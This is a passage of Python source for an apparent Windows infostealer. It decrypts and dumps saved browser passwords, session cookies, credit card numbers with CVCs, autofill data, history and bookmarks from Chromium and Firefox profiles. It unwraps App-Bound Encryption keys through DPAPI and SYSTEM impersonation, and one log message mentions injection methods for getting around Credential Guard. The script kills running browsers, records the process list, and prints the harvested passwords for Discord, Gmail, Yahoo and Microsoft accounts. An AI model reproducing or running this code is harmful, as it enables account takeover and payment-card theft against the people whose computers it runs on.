    if not history_db.exists():
        return []
        
    db_copy = fetch_sqlite_copy(history_db)
    if not db_copy:
        return []
        
    try:
        con = sqlite3.connect(db_copy)
        cur = con.cursor()
        cur.execute("SELECT url, title, visit_count, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 1000")
        rows = cur.fetchall()
        con.close()
        try: os.remove(db_copy)
        except: pass
        
        history_items = []
        for url, title, visit_count, last_visit in rows:
            date_str = get_chrome_datetime(last_visit)
            history_items.append(f"{url}\t{title}\t{visit_count}\t{date_str}")
            
        return history_items
    except Exception as e:
        logger.error(f"Error extracting history: {e}")
        if os.path.exists(db_copy):
            try: os.remove(db_copy)
            except: pass
        return []

def extract_credit_cards(profile_path, master_key, fallback_key=None):
    web_data_db = profile_path / "Web Data"
    if not web_data_db.exists():
        return []
        
    db_copy = fetch_sqlite_copy(web_data_db)
    if not db_copy:
        return []
        
    try:
        con = sqlite3.connect(db_copy)
        cur = con.cursor()
        
        local_cvcs = {}
        try:
            cur.execute("SELECT guid, value_encrypted FROM local_stored_cvc")
            for guid, encrypted in cur.fetchall():
                local_cvcs[guid] = encrypted
        except sqlite3.OperationalError:
            pass
            
        server_cvcs = {}
        try:
            cur.execute("SELECT instrument_id, value_encrypted FROM server_stored_cvc")
            for inst_id, encrypted in cur.fetchall():
                server_cvcs[str(inst_id)] = encrypted
        except sqlite3.OperationalError:
            pass

        cards = []
        
        try:
            cur.execute("SELECT guid, name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards")
            for guid, name, exp_m, exp_y, enc_num in cur.fetchall():
                try:
                    decrypted_num = decrypt_aes_gcm_value(enc_num, master_key, fallback_key=fallback_key, is_password=True)
                    if not decrypted_num or decrypted_num in ("DECRYPT_FAILED", "NO_MASTER_KEY", "<encrypted_raw>"):
                         decrypted_num = "DECRYPT_FAILED"
                    
                    cvc = "N/A"
                    if guid in local_cvcs and (master_key or fallback_key):
                        decrypted_cvc = decrypt_aes_gcm_value(local_cvcs[guid], master_key, fallback_key=fallback_key, is_password=True)
                        if decrypted_cvc and decrypted_cvc not in ("DECRYPT_FAILED", "NO_MASTER_KEY", "<encrypted_raw>"):
                            cvc = decrypted_cvc
                            
                    cards.append(f"================\nGUID: {guid}\nNAME: {name}\nNUMBER: {decrypted_num}\nVALID: {exp_m}/{exp_y}\nCVC: {cvc}\nTYPE: Local Card")
                except Exception as e:
                    logger.error(f"Error processing local card {guid}: {e}")
        except sqlite3.OperationalError as e:
            logger.error(f"OperationalError querying credit_cards: {e}")

        try:
            cur.execute("SELECT id, name_on_card, exp_month, exp_year, last_four FROM masked_credit_cards")
            for card_id, name, exp_m, exp_y, last_four in cur.fetchall():
                try:
                    decrypted_num = f"**** **** **** {last_four}"
                    
                    cvc = "N/A"
                    if str(card_id) in server_cvcs and (master_key or fallback_key):
                        decrypted_cvc = decrypt_aes_gcm_value(server_cvcs[str(card_id)], master_key, fallback_key=fallback_key, is_password=True)
                        if decrypted_cvc and decrypted_cvc not in ("DECRYPT_FAILED", "NO_MASTER_KEY", "<encrypted_raw>"):
                            cvc = decrypted_cvc
                            
                    cards.append(f"================\nID: {card_id}\nNAME: {name}\nNUMBER: {decrypted_num}\nVALID: {exp_m}/{exp_y}\nCVC: {cvc}\nTYPE: Masked/Server Card")
                except Exception as e:
                    logger.error(f"Error processing server card {card_id}: {e}")
        except sqlite3.OperationalError as e:
            logger.error(f"OperationalError querying masked_credit_cards: {e}")
            
        con.close()
        try: os.remove(db_copy)
        except: pass
        return cards
    except Exception as e:
        logger.error(f"Error extracting credit cards: {e}")
        if os.path.exists(db_copy):
            try: os.remove(db_copy)
            except: pass
        return []

def get_master_key(browser_config):
    """Returns (v20_key, v10_legacy_key) tuple. Either may be None.
    v20_key = App-Bound Encryption key (ABE, for v20 blobs)
    v10_key = Legacy DPAPI key (for v10/v11 blobs, used as fallback)"""
    logger.info(f"Getting master key for {browser_config['name']}")
    v20_key = None
    v10_key = None
    
    try:
        user_profile = os.environ['USERPROFILE']
        local_state_path = os.path.join(user_profile, browser_config['local_state'])
        logger.debug(f"Local state path: {local_state_path}")
        
        if not os.path.exists(local_state_path):
            logger.warning("Local state file not found")
            return None, None
            
        with open(local_state_path, "r", encoding="utf-8") as f:
            local_state = json.load(f)
        
        os_crypt = local_state.get("os_crypt", {})
        
        # === ATTEMPT 1: App-Bound encrypted_key (ABE v20) ===
        if "app_bound_encrypted_key" in os_crypt:
            try:
                logger.debug("Found app_bound_encrypted_key")
                key_blob_encrypted = binascii.a2b_base64(os_crypt["app_bound_encrypted_key"])[4:]
                
                # Try DPAPI in user context first (works on some Chrome versions)
                try:
                    key_blob_system_decrypted = windows.crypto.dpapi.unprotect(key_blob_encrypted)
                except Exception:
                    # Fall back to SYSTEM impersonation
                    logger.debug("User-context DPAPI failed, attempting SYSTEM impersonation")
                    with impersonate_system():
                        key_blob_system_decrypted = windows.crypto.dpapi.unprotect(key_blob_encrypted)
                
                logger.debug("DPAPI decrypt succeeded: system_blob_len=%d", len(key_blob_system_decrypted))
                logger.debug("Decrypting user key blob")
                key_blob_user_decrypted = windows.crypto.dpapi.unprotect(key_blob_system_decrypted)
                logger.debug("User key blob length after second DPAPI decrypt: %d bytes", len(key_blob_user_decrypted))

                logger.debug("Parsing decrypted key blob")
                parsed_data = parse_key_blob(key_blob_user_decrypted)
                
                logger.info("ABE blob details: flag=%d, parsed_key_len=%d, edge_v20=%s, raw_data_len=%d",
                            parsed_data.get('flag', 0),
                            len(parsed_data.get('key', b'')),
                            bool(parsed_data.get('edge_v20')),
                            len(parsed_data.get('raw_data', b'')))

                if parsed_data['flag'] in (1, 2, 3):
                    mk = derive_v20_master_key(parsed_data, browser_config['key_name'])
                    if mk and len(mk) >= 32:
                        logger.debug("ABE v20 master key derived successfully")
                        v20_key = mk
                    else:
                        logger.error("derive_v20_master_key returned invalid key")
                        # Last-ditch: try using the raw user-decrypted blob as the key
                        if key_blob_user_decrypted and len(key_blob_user_decrypted) >= 32:
                            logger.debug("Last-ditch: using raw user-decrypted blob tail as master key")
                            v20_key = key_blob_user_decrypted[-32:]
                else:
                    # Try to use parsed data key if available (Edge flag 231, Brave flag 97, etc.)
                    if 'key' in parsed_data and parsed_data['key'] and len(parsed_data['key']) >= 32:
                        logger.debug(f"Using parsed 32-byte key (flag {parsed_data['flag']})")
                        v20_key = parsed_data['key'][:32]
                    # Fallback: raw user-decrypted blob last 32 bytes
                    if not v20_key and key_blob_user_decrypted and len(key_blob_user_decrypted) >= 32:
                        logger.debug("Returning raw key data (unknown flag) - last 32 bytes")
                        v20_key = key_blob_user_decrypted[-32:]
            except Exception as e:
                logger.error(f"ABE v20 key extraction failed: {e}")
        
        # === ATTEMPT 2: Legacy encrypted_key (v10 DPAPI) — ALWAYS try this ===
        # Even if ABE succeeded, we need both keys because some data may use v10
        if "encrypted_key" in os_crypt:
            try:
                logger.debug("Attempting legacy encrypted_key extraction")
                key_blob_encrypted = binascii.a2b_base64(os_crypt["encrypted_key"])[5:]
                v10_key = windows.crypto.dpapi.unprotect(key_blob_encrypted)
                if v10_key and len(v10_key) >= 32:
                    v10_key = v10_key[-32:]
                    logger.debug("Legacy v10 master key retrieved successfully")
                else:
                    v10_key = None
            except Exception as e:
                logger.error(f"Legacy key extraction failed: {e}")
        
        # Return what we have
        if v20_key or v10_key:
            logger.debug(f"get_master_key result: v20={'YES' if v20_key else 'NO'}, v10={'YES' if v10_key else 'NO'}")
            return v20_key, v10_key
        
        # === ATTEMPT 3: Try os_crypt.encrypted_key without DPAPI header ===
        if "encrypted_key" in os_crypt:
            try:
                logger.debug("Attempting direct encrypted_key (no DPAPI header assumption)")
                raw_key = binascii.a2b_base64(os_crypt["encrypted_key"])
                if len(raw_key) >= 32:
                    logger.debug("Using raw encrypted_key as master key")
                    return raw_key[-32:], None
            except Exception:
                pass
        
        logger.warning("No encrypted key found in local state or all methods failed")
        return None, None
    except Exception as e:
        logger.error(f"Error getting master key: {e}")
        return None, None

def process_chromium_browser(browser_name, browser_config):
    logger.info("Processing Chromium browser: %s (data_path=%s)", browser_name, browser_config['data_path'])
    user_profile = os.environ['USERPROFILE']
    browser_data_path = pathlib.Path(user_profile) / browser_config['data_path']
    
    if not browser_data_path.exists():
        logger.warning(f"Browser data path not found: {browser_data_path}")
        return
        
    master_key, legacy_key = get_master_key(browser_config)
    cg_active = is_credential_guard_active()
    
    if not master_key and not legacy_key:
        logger.warning("Could not retrieve any master key - sensitive data will not be decrypted")
        if cg_active:
            logger.critical("Credential Guard (LsaIso.exe) is ACTIVE. Offline ABE v20 decryption is blocked. "
                            "Use COM IElevator injection or hardware breakpoint module for ABE data.")
    else:
        logger.debug("Master key(s) retrieved: v20=%s, v10=%s",
                     "YES" if master_key else "NO",
                     "YES" if legacy_key else "NO")
        
    profiles = [p for p in browser_data_path.iterdir() if
                p.is_dir() and (p.name == "Default" or p.name.startswith("Profile"))]

    logger.info("Found %d Chromium profiles under %s", len(profiles), browser_data_path)

    for profile_dir in profiles:
        profile_name = profile_dir.name.lower()
        profile_output_dir = OUTPUT_BASE_DIR / browser_name / profile_name
        logger.info("Processing Chromium profile: %s (output=%s)", profile_name, profile_output_dir)
        logger.debug("Profile contents: cookies=%s, logins=%s, webdata=%s",
                     (profile_dir / "Network" / "Cookies").exists(),
                     (profile_dir / "Login Data").exists(),
                     (profile_dir / "Web Data").exists())
        
        profile_output_dir = OUTPUT_BASE_DIR / browser_name / profile_name
        profile_output_dir.mkdir(parents=True, exist_ok=True)
        
        cookie_db_path = profile_dir / "Network" / "Cookies"
        login_db_path = profile_dir / "Login Data"
        webdata_db_path = profile_dir / "Web Data"

        # Bookmarks
        bookmarks = extract_bookmarks(profile_dir)
        if bookmarks:
            with open(profile_output_dir / "bookmarks.txt", "w", encoding="utf-8") as f:
                f.write("# Name\tURL\n")
                for b in bookmarks:
                    f.write(f"{b}\n")
            logger.debug(f"Extracted {len(bookmarks)} bookmarks")

        # History
        history = extract_history(profile_dir)
        if history:
            with open(profile_output_dir / "history.txt", "w", encoding="utf-8") as f:
                f.write("# URL\tTitle\tVisit Count\tLast Visit\n")
                for h in history:
                    f.write(f"{h}\n")
            logger.debug(f"Extracted {len(history)} history items")

        # Credit Cards
        cards = extract_credit_cards(profile_dir, master_key, fallback_key=legacy_key)
        if cards:
            with open(profile_output_dir / "credit_cards.txt", "w", encoding="utf-8") as f:
                f.write("# Credit Cards\n")
                for c in cards:
                    f.write(f"{c}\n\n")
            logger.debug(f"Extracted {len(cards)} credit cards")

        # Cookies
        try:
            if cookie_db_path.exists():
                logger.debug(f"Processing cookies from {cookie_db_path}")
                cookie_copy = fetch_sqlite_copy(cookie_db_path)
                if cookie_copy:
                    con = sqlite3.connect(cookie_copy)
                    cur = con.cursor()
                    
                    db_version = get_db_version(cur)
                    has_domain_hash = db_version >= 24
                    logger.debug(f"Cookie DB version: {db_version}, has_domain_hash: {has_domain_hash}")
                    
                    cur.execute("""
                        SELECT host_key, name, path, expires_utc, is_secure, is_httponly,
                               CAST(encrypted_value AS BLOB), value
                        FROM cookies;
                    """)
                    cookies = cur.fetchall()
                    logger.debug(f"Found {len(cookies)} cookies")
                    
                    with open(profile_output_dir / "cookies.txt", "w", encoding="utf-8") as f:
                        f.write("# Netscape HTTP Cookie File\n")
                        f.write("# domain\tflag\tpath\tsecure\thttponly\texpiration\tname\tvalue\n")
                        success_count = 0
                        total_encrypted = 0
                        v20_success = 0
                        v10_success = 0
                        for host, name, path, expires, secure, httponly, encrypted_value, plain_value in cookies:
                            value_str = ""
                            
                            if encrypted_value and len(encrypted_value) > 0:
                                total_encrypted += 1
                                prefix = encrypted_value[:3] if len(encrypted_value) >= 3 else b""
                                
                                if prefix in (b"v10", b"v11", b"v20"):
                                    decrypted = decrypt_aes_gcm_value(
                                        encrypted_value, master_key, fallback_key=legacy_key,
                                        domain_hash_prefix=has_domain_hash,
                                        is_password=False
                                    )
                                    if decrypted and decrypted not in ("DECRYPT_FAILED", "NO_MASTER_KEY", "<encrypted_raw>"):
                                        value_str = decrypted
                                        success_count += 1
                                    else:
                                        value_str = decrypted if decrypted else "DECRYPT_FAILED"
                                else:
                                    try:
                                        decrypted = windows.crypto.dpapi.unprotect(bytes(encrypted_value))
                                        value_str = decrypted.decode('utf-8', errors='replace')
                                        success_count += 1
                                    except Exception:
                                        try:
                                            value_str = encrypted_value.decode('utf-8')
                                        except Exception:
                                            value_str = f"<encrypted:{binascii.hexlify(encrypted_value[:16]).decode()}>"
                            elif plain_value:
                                value_str = plain_value
                                
                            flag = "TRUE" if (host and host.startswith('.')) else "FALSE"
                            secure_str = "TRUE" if secure else "FALSE"
                            httponly_str = "TRUE" if httponly else "FALSE"
                            
                            unix_exp = chrome_time_to_unix_seconds(expires)
                            
                            path_str = path if path else "/"
                            f.write(f"{host}\t{flag}\t{path_str}\t{secure_str}\t{httponly_str}\t{unix_exp}\t{name}\t{value_str}\n")
                        logger.debug(f"Decrypted {success_count}/{total_encrypted} encrypted cookies")
                    con.close()
                    try: os.remove(cookie_copy)
                    except: pass
            else:
                logger.debug("No cookie DB found")
        except Exception as e:
            logger.error(f"Error processing cookies: {e}")

        # Logins (Passwords)
        try:
            if login_db_path.exists():
                logger.debug(f"Processing logins from {login_db_path}")
                con = sqlite3.connect(pathlib.Path(login_db_path).as_uri() + "?mode=ro", uri=True)
                cur = con.cursor()
                cur.execute("SELECT origin_url, username_value, CAST(password_value AS BLOB) FROM logins;")
                logins = cur.fetchall()
                logger.debug(f"Found {len(logins)} logins")
                
                with open(profile_output_dir / "passwords.txt", "w", encoding="utf-8") as f:
                    f.write("# Passwords\n")
                    success_count = 0
                    for login in logins:
                        if login[2]:
                            decrypted = decrypt_aes_gcm_value(login[2], master_key, fallback_key=legacy_key, is_password=True)
                            if decrypted and decrypted not in ("DECRYPT_FAILED", "NO_MASTER_KEY", "<encrypted_raw>"):
                                success_count += 1
                            if decrypted == "NO_MASTER_KEY":
                                decrypted = "ABE_BLOCKED_NO_KEY (CG/ABE active or key missing)"
                            elif decrypted == "DECRYPT_FAILED":
                                decrypted = "DECRYPT_FAILED (wrong key or corrupted)"
                            f.write(f"URL: {login[0]}\nUsername: {login[1]}\nPassword: {decrypted}\n\n")
                    logger.debug(f"Successfully decrypted {success_count} passwords")
                con.close()
            else:
                logger.debug("No login DB found")
        except Exception as e:
            logger.error(f"Error processing logins: {e}")

        # Autofill
        try:
            if webdata_db_path.exists():
                logger.debug(f"Processing autofill from {webdata_db_path}")
                db_copy = fetch_sqlite_copy(webdata_db_path)
                if db_copy:
                    con = sqlite3.connect(db_copy)
                    cur = con.cursor()
                    cur.execute("SELECT name, value FROM autofill;")
                    autofills = cur.fetchall()
                    logger.debug(f"Found {len(autofills)} autofill entries")
                    
                    with open(profile_output_dir / "auto_fills.txt", "w", encoding="utf-8") as f:
                        for name, value in autofills:
                            if name and name.strip():
                                value_str = ""
                                if isinstance(value, bytes) and len(value) > 0:
                                    prefix = value[:3] if len(value) >= 3 else b""
                                    if prefix in (b"v10", b"v11", b"v20"):
                                        decrypted = decrypt_aes_gcm_value(value, master_key, fallback_key=legacy_key)
                                        value_str = decrypted if decrypted else "DECRYPT_FAILED"
                                    else:
                                        try:
                                            value_str = windows.crypto.dpapi.unprotect(bytes(value)).decode('utf-8', errors='replace')
                                        except Exception:
                                            try:
                                                value_str = value.decode('utf-8', errors='replace')
                                            except Exception:
                                                value_str = str(value)
                                else:
                                    value_str = str(value) if value else ""
                                f.write(f"Field: {name}\nValue: {value_str}\n\n")
                    con.close()
                    try: os.remove(db_copy)
                    except: pass
            else:
                logger.debug("No webdata DB found")
        except Exception as e:
            logger.error(f"Error processing autofill: {e}")

def extract_gecko_history(profile_path):
    places_db = profile_path / "places.sqlite"
    if not places_db.exists():
        return []
    
    db_copy = fetch_sqlite_copy(places_db)
    if not db_copy:
        return []
        
    try:
        con = sqlite3.connect(db_copy)
        cur = con.cursor()
        cur.execute("SELECT url, title, visit_count, last_visit_date FROM moz_places ORDER BY last_visit_date DESC LIMIT 1000")
        rows = cur.fetchall()
        con.close()
        try: os.remove(db_copy)
        except: pass
        
        history_items = []
        for url, title, visit_count, last_visit in rows:
            date_str = "Unknown"
            if last_visit:
                try:
                    date_str = datetime.fromtimestamp(last_visit / 1000000).strftime("%Y-%m-%d %H:%M:%S")
                except: pass
            
            title_str = title if title else "No Title"
            history_items.append(f"{url}\t{title_str}\t{visit_count}\t{date_str}")
            
        return history_items
    except Exception as e:
        logger.error(f"Error extracting gecko history: {e}")
        if os.path.exists(db_copy):
            try: os.remove(db_copy)
            except: pass
        return []

def extract_gecko_bookmarks(profile_path):
    places_db = profile_path / "places.sqlite"
    if not places_db.exists():
        return []
    
    db_copy = fetch_sqlite_copy(places_db)
    if not db_copy:
        return []
        
    try:
        con = sqlite3.connect(db_copy)
        cur = con.cursor()
        cur.execute("""
            SELECT b.title, p.url 
            FROM moz_bookmarks b 
            JOIN moz_places p ON b.fk = p.id 
            WHERE b.type = 1
        """)
        rows = cur.fetchall()
        con.close()
        try: os.remove(db_copy)
        except: pass
        
        bookmarks = []
        for title, url in rows:
            name = title if title else "Unknown"
            bookmarks.append(f"{name}\t{url}")
            
        return bookmarks
    except Exception as e:
        logger.error(f"Error extracting gecko bookmarks: {e}")
        if os.path.exists(db_copy):
            try: os.remove(db_copy)
            except: pass
        return []

def extract_gecko_autofill(profile_path):
    form_db = profile_path / "formhistory.sqlite"
    if not form_db.exists():
        return []
        
    db_copy = fetch_sqlite_copy(form_db)
    if not db_copy:
        return []
        
    try:
        con = sqlite3.connect(db_copy)
        cur = con.cursor()
        cur.execute("SELECT fieldname, value, timesUsed, firstUsed, lastUsed FROM moz_formhistory")
        rows = cur.fetchall()
        con.close()
        try: os.remove(db_copy)
        except: pass
        autofills = []
        for fieldname, value, times, first, last in rows:
            autofills.append(f"Field: {fieldname}\nValue: {value}\nTimes Used: {times}\n\n")
            
        return autofills
    except Exception as e:
        logger.error(f"Error extracting gecko autofill: {e}")
        if os.path.exists(db_copy):
            try: os.remove(db_copy)
            except: pass
        return []

def get_gecko_profile_dirs(browser_data_path):
    """Return only real profile directories for Gecko browsers using profiles.ini when available."""
    profiles_ini = browser_data_path / "profiles.ini"
    candidates = []

    if profiles_ini.exists():
        try:
            parser = configparser.ConfigParser()
            parser.read(profiles_ini, encoding="utf-8")
            for section in parser.sections():
                if not section.startswith("Profile"):
                    continue
                path_value = parser.get(section, "Path", fallback="")
                if not path_value:
                    continue
                candidate = pathlib.Path(path_value)
                if not candidate.is_absolute():
                    candidate = browser_data_path / candidate
                if candidate.exists() and candidate.is_dir():
                    candidates.append(candidate)
        except Exception as e:
            logger.debug(f"Could not parse profiles.ini for {browser_data_path}: {e}")

    if candidates:
        seen = set()
        unique = []
        for candidate in candidates:
            key = str(candidate.resolve())
            if key not in seen:
                seen.add(key)
                unique.append(candidate)
        return unique

    # Fallback: keep only directories that look like real profile folders.
    real_profile_markers = ("key4.db", "cookies.sqlite", "places.sqlite", "logins.json", "formhistory.sqlite")
    return [p for p in browser_data_path.iterdir() if p.is_dir() and any((p / marker).exists() for marker in real_profile_markers)]


def process_gecko_browser(browser_name, browser_config):
    logger.info("Processing Gecko browser: %s (data_path=%s)", browser_name, browser_config['data_path'])
    user_profile = os.environ['USERPROFILE']
    browser_data_path = pathlib.Path(user_profile) / browser_config['data_path']
    
    if not browser_data_path.exists():
        logger.warning(f"Browser data path not found: {browser_data_path}")
        return

    # Try key4.db first (Firefox 113+), fall back to NSS PK11SDR (older Firefox)
    key4_master_key = FirefoxKey4Handler.get_master_key(browser_data_path)
    
    nss_handler = NSSHandler(browser_name)
    if not nss_handler.loaded and not key4_master_key:
        logger.error("Could not load NSS library and no key4.db master key found")
        return

    profiles = get_gecko_profile_dirs(browser_data_path)
    logger.info("Found %d Gecko profiles under %s", len(profiles), browser_data_path)

    for profile_dir in profiles:
        profile_name = profile_dir.name
        profile_output_dir = OUTPUT_BASE_DIR / browser_name / profile_name
        logger.info("Processing Gecko profile: %s (output=%s)", profile_name, profile_output_dir)
        logger.debug("Profile contents: cookies=%s, logins=%s, places=%s",
                     (profile_dir / "cookies.sqlite").exists(),
                     (profile_dir / "logins.json").exists(),
                     (profile_dir / "places.sqlite").exists())
        
        # Try per-profile key4.db first
        profile_key = FirefoxKey4Handler.get_master_key(profile_dir)
        use_key4 = profile_key is not None
        
        # Fall back to NSS for this profile
        nss_ok = False
        if not profile_key:
            nss_ok = nss_handler.init_profile(profile_dir)
            if not nss_ok:
                logger.error(f"Skipping profile {profile_name} - no key4.db key and NSS init failed")
                continue

        profile_output_dir = OUTPUT_BASE_DIR / browser_name / profile_name
        profile_output_dir.mkdir(parents=True, exist_ok=True)
        
        cookies_db = profile_dir / "cookies.sqlite"
        logins_json = profile_dir / "logins.json"

        # Cookies
        if cookies_db.exists():
            try:
                logger.debug(f"Processing cookies from {cookies_db}")
                cookie_copy = fetch_sqlite_copy(cookies_db)
                if cookie_copy:
                    con = sqlite3.connect(cookie_copy)
                    cur = con.cursor()
                    cur.execute("SELECT host, name, path, expiry, isSecure, isHttpOnly, value FROM moz_cookies")
                    cookies = cur.fetchall()
                    logger.debug(f"Found {len(cookies)} cookies")
                    
                    with open(profile_output_dir / "cookies.txt", "w", encoding="utf-8") as f:
                        f.write("# Netscape HTTP Cookie File\n")
                        for host, name, path, expiry, secure, httponly, value in cookies:
                            value_str = value if value else ""
                            
                            if isinstance(value_str, str) and value_str.startswith("~"):
                                if use_key4 and profile_key:
                                    # key4.db path
                                    try:
                                        data = base64.b64decode(value_str[1:])
                                        if len(data) >= 3:
                                            iv = data[3:15]
                                            ct = data[15:-16]
                                            tag = data[-16:]
                                            cipher = AES.new(profile_key, AES.MODE_GCM, nonce=iv)
                                            decrypted = cipher.decrypt_and_verify(ct, tag)
                                            value_str = decrypted.decode('utf-8', errors='ignore')
                                    except Exception:
                                        pass
                                elif nss_handler.loaded and nss_ok:
                                    decrypted = nss_handler.decrypt(value_str)
                                    if decrypted:
                                        value_str = decrypted
                            
                            flag = "TRUE" if host and host.startswith('.') else "FALSE"
                            secure_str = "TRUE" if secure else "FALSE"
                            httponly_str = "TRUE" if httponly else "FALSE"
                            expiry_str = str(int(expiry)) if expiry else "0"
                            path_str = path if path else "/"
                            
                            f.write(f"{host}\t{flag}\t{path_str}\t{secure_str}\t{httponly_str}\t{expiry_str}\t{name}\t{value_str}\n")
                    con.close()
                    try: os.remove(cookie_copy)
                    except: pass
            except Exception as e:
                logger.error(f"Error extracting Firefox cookies: {e}")

        # Logins
        if logins_json.exists():
            try:
                with open(logins_json, "r", encoding="utf-8") as f:
                    data = json.load(f)
                    
                with open(profile_output_dir / "passwords.txt", "w", encoding="utf-8") as f:
                    f.write("# Firefox Passwords\n")
                    for login in data.get("logins", []):
                        hostname = login.get("hostname", "Unknown")
                        username = login.get("encryptedUsername", "")
                        password = login.get("encryptedPassword", "")
                        
                        decrypted_username = None
                        decrypted_password = None
                        
                        if use_key4 and profile_key:
                            # key4.db NSS-style decryption
                            try:
                                if username:
                                    data = base64.b64decode(username)
                                    if len(data) >= 3:
                                        iv = data[3:15]
                                        ct = data[15:-16]
                                        tag = data[-16:]
                                        cipher = AES.new(profile_key, AES.MODE_GCM, nonce=iv)
                                        decrypted_username = cipher.decrypt_and_verify(ct, tag).decode('utf-8', errors='ignore')
                            except Exception:
                                pass
                            try:
                                if password:
                                    data = base64.b64decode(password)
                                    if len(data) >= 3:
                                        iv = data[3:15]
                                        ct = data[15:-16]
                                        tag = data[-16:]
                                        cipher = AES.new(profile_key, AES.MODE_GCM, nonce=iv)
                                        decrypted_password = cipher.decrypt_and_verify(ct, tag).decode('utf-8', errors='ignore')
                            except Exception:
                                pass
                        
                        if decrypted_username is None and nss_handler.loaded and nss_ok:
                            decrypted_username = nss_handler.decrypt(username) if username else username
                        if decrypted_password is None and nss_handler.loaded and nss_ok:
                            decrypted_password = nss_handler.decrypt(password) if password else password
                        
                        if decrypted_username is None:
                            decrypted_username = username if username else ""
                        if decrypted_password is None:
                            decrypted_password = password if password else ""
                            
                        f.write(f"URL: {hostname}\nUsername: {decrypted_username}\nPassword: {decrypted_password}\n\n")
            except Exception as e:
                logger.error(f"Error extracting Firefox logins: {e}")

        # Bookmarks
        bookmarks = extract_gecko_bookmarks(profile_dir)
        if bookmarks:
            with open(profile_output_dir / "bookmarks.txt", "w", encoding="utf-8") as f:
                f.write("# Name\tURL\n")
                for b in bookmarks:
                    f.write(f"{b}\n")
            logger.debug(f"Extracted {len(bookmarks)} bookmarks")

        # History
        history = extract_gecko_history(profile_dir)
        if history:
            with open(profile_output_dir / "history.txt", "w", encoding="utf-8") as f:
                f.write("# URL\tTitle\tVisit Count\tLast Visit\n")
                for h in history:
                    f.write(f"{h}\n")
            logger.debug(f"Extracted {len(history)} history items")

        # Autofill
        autofills = extract_gecko_autofill(profile_dir)
        if autofills:
            with open(profile_output_dir / "auto_fills.txt", "w", encoding="utf-8") as f:
                for a in autofills:
                    f.write(f"{a}\n")
            logger.debug(f"Extracted {len(autofills)} autofill entries")
        
        if nss_ok:
            nss_handler.shutdown()

def save_process_list(output_dir):
    try:
        proc_file = output_dir / "process.txt"
        cmd = [
            "powershell",
            "-NoProfile",
            "-Command",
            'Get-CimInstance Win32_Process | Select-Object ProcessId,Name,ExecutablePath,CommandLine,ParentProcessId,WorkingSetSize | ConvertTo-Json -Depth 1'
        ]
        output = subprocess.check_output(cmd, stderr=subprocess.DEVNULL, encoding='utf-8', errors='ignore')
        processes = json.loads(output)
        if isinstance(processes, dict):
            processes = [processes]

        with open(proc_file, "w", encoding="utf-8") as f:
            for proc in processes:
                f.write(f"PID: {proc.get('ProcessId')}\n")
                f.write(f"Name: {proc.get('Name')}\n")
                f.write(f"ExecutablePath: {proc.get('ExecutablePath')}\n")
                f.write(f"CommandLine: {proc.get('CommandLine')}\n")
                f.write(f"ParentProcessId: {proc.get('ParentProcessId')}\n")
                f.write(f"WorkingSetSize: {proc.get('WorkingSetSize')}\n")
                f.write("\n")
        logger.debug(f"Saved process list to {proc_file}")
        return True
    except Exception as e:
        logger.error(f"Error saving process list: {e}")
        return False

def kill_browser_process(browser_config):
    try:
        subprocess.check_call(["taskkill", "/f", "/im", browser_config["process_name"]], 
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        logger.debug(f"Killed {browser_config['process_name']}")
    except:
        pass

def summarize_passwords(output_root: pathlib.Path):
    """Print compact password summaries for key domains and return counts."""
    target_domains = ("discord", "gmail", "yahoo", "live", "microsoft")
    grouped = {name: [] for name in target_domains}

    for passwords_file in output_root.rglob("passwords.txt"):
        try:
            text = passwords_file.read_text(encoding="utf-8", errors="ignore")
        except Exception:
            continue

        for entry in text.split("\n\n"):
            if not entry.strip():
                continue
            url = ""
            password = ""
            for line in entry.splitlines():
                if line.startswith("URL:"):
                    url = line.split(":", 1)[1].strip().lower()
                elif line.startswith("Password:"):
                    password = line.split(":", 1)[1].strip()
            if not url or not password:
                continue

            for domain in target_domains:
                if domain in url:
                    grouped[domain].append(password)

    print("-----")
    for domain in target_domains:
        passwords = sorted(set(grouped[domain]))
        if passwords:
            print(f"{domain}: {', '.join(passwords)}")

    return grouped


def summarize_cookies_and_passwords(output_root: pathlib.Path):
    cookie_total = 0
    password_total = 0

    for cookies_file in output_root.rglob("cookies.txt"):
        try:
            lines = cookies_file.read_text(encoding="utf-8", errors="ignore").splitlines()
            if len(lines) > 2:
                cookie_total += len(lines) - 2
        except Exception:
            continue

    for passwords_file in output_root.rglob("passwords.txt"):
        try:
            text = passwords_file.read_text(encoding="utf-8", errors="ignore")
            password_total += sum(1 for entry in text.split("\n\n") if "Password:" in entry and entry.strip())
        except Exception:
            continue

    print(f"c; {cookie_total}")
    print(f"p; {password_total}")
    summarize_passwords(output_root)


def main():
    OUTPUT_BASE_DIR.mkdir(parents=True, exist_ok=True)
    setup_logging(OUTPUT_BASE_DIR)
    save_process_list(OUTPUT_BASE_DIR)

    logger.info("Starting browser data extraction for %d configured browsers", len(BROWSERS))
    
    if not is_admin():
        logger.error("Admin privileges required - not found")
        
    for browser_name, browser_config in BROWSERS.items():
        try:
            logger.info("Starting browser pass for %s (%s)", browser_config['name'], browser_name)
            
            if browser_config['type'] == 'chromium':
                data_path = pathlib.Path(os.environ['USERPROFILE']) / browser_config['data_path']
                if data_path.exists():
                    kill_browser_process(browser_config)
                    process_chromium_browser(browser_name, browser_config)
                else:
                    logger.debug(f"{browser_config['name']} data path not found, skipping")
                    
            elif browser_config['type'] == 'gecko':
                data_path = pathlib.Path(os.environ['USERPROFILE']) / browser_config['data_path']
                if data_path.exists():
                    kill_browser_process(browser_config)
                    process_gecko_browser(browser_name, browser_config)
                else:
                    logger.debug(f"{browser_config['name']} data path not found, skipping")
                    
        except Exception as e:
            logger.error(f"Error processing browser {browser_name}: {e}")
            
    save_process_list(OUTPUT_BASE_DIR)
    summarize_cookies_and_passwords(OUTPUT_BASE_DIR)
    logger.info("Browser data extraction complete")

if __name__ == "__main__":
    main()